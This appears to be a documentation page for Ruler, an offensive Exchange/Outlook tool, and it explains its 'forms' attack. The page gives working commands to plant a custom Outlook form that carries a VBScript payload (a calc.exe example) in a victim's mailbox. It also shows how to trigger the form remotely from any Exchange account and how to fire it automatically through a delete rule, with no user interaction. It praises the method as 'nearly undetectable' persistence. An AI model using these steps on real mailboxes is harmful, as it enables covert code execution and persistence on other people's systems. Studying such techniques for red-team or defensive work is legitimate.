# Forms

Ruler can also get shell through custom forms. This is especially useful for persistence, as a form can lie dormant in the inbox, nearly undetectable.

The basic premise behind forms is explained in the [Outlook forms and shells].

To access the Forms option, you need to use the **form** command. There are multiple sub-commands to forms:

* [display](#display)
* [add](#add)
* [delete](#delete)

## Setup

If you use the forms attack, you need to ensure that the **templates** folder is present in the current working directory. Ruler will need the files contained in this directory. Please copy the following files into it:

* img0.bin
* img1.bin
* formstemplate.bin
* formsdeletetemplate.bin

# Display

You can view all existing forms using the ```display``` command. This fetches the list of existing forms from the exchange server and provides you with the full form name.

```
./ruler --email john@msf.com form display
```


# Add

Unlike Rules, forms don't require a WebDAV instacnce and VBScript can be executed directly. A sample VBScript entry would be:

```
CreateObject("Wscript.Shell").Run "calc.exe", 0, False
```

The script needs to be supplied in either a file, or on the command line. To create a custom form:

```
./ruler --email john@msf.com form add --suffix superduper --input /tmp/command.txt --send
```

This will create a new form, of message class _IPM.Note.superduper_ and use the script found in _/tmp/command.txt_ as the VBScript to execute. Using ```--send``` simply task Ruler to send an email to the user, using their own account, and ensuring the correct message class is set (which triggers the form).

To trigger an existing form, you don't need send the email from the account that the form was created on. This is great for persistence, you simply need to have a valid Exchange based account (outlook.com is great) and know the suffix used for the form.

```
./ruler --email alice@outlook.com form send --target john@msf.com --suffix superduper
```

## Trigger Form with a Rule

Nick Landers ([@monoxgas]) found that a form without event triggers, would call the VBScript payload on delete. This delete can be automated by creating a client-side rule to delete the message as it arrives in the mailbox.

This is a great way to auto-trigger the form, without requiring any user interaction. Ruler can automate this for you if you supply the ```--rule``` flag:

```
./ruler --email john@msf.com form add --suffix superduper --input /tmp/command.txt --rule --send
```

You will need to delete the newly created rule once your payload has triggered. This can be done using the delete command outlined [rules].


# Delete

Deleting an existing is done in a similar way to deleting rules.

```
./ruler --email john@msf.com form delete --suffix superduper
```

If the form has a rule associated with it (you used ```--rule``` when creating the form), Ruler will detect the rule and offer to delete it for you.


[rules]:<https://github.com/sensepost/ruler/wiki/rules#delete>
[Outlook forms and shells]: <https://sensepost.com/blog/2017/outlook-forms-and-shells/>
[@monoxgas]:<https://twitter.com/monoxgas>
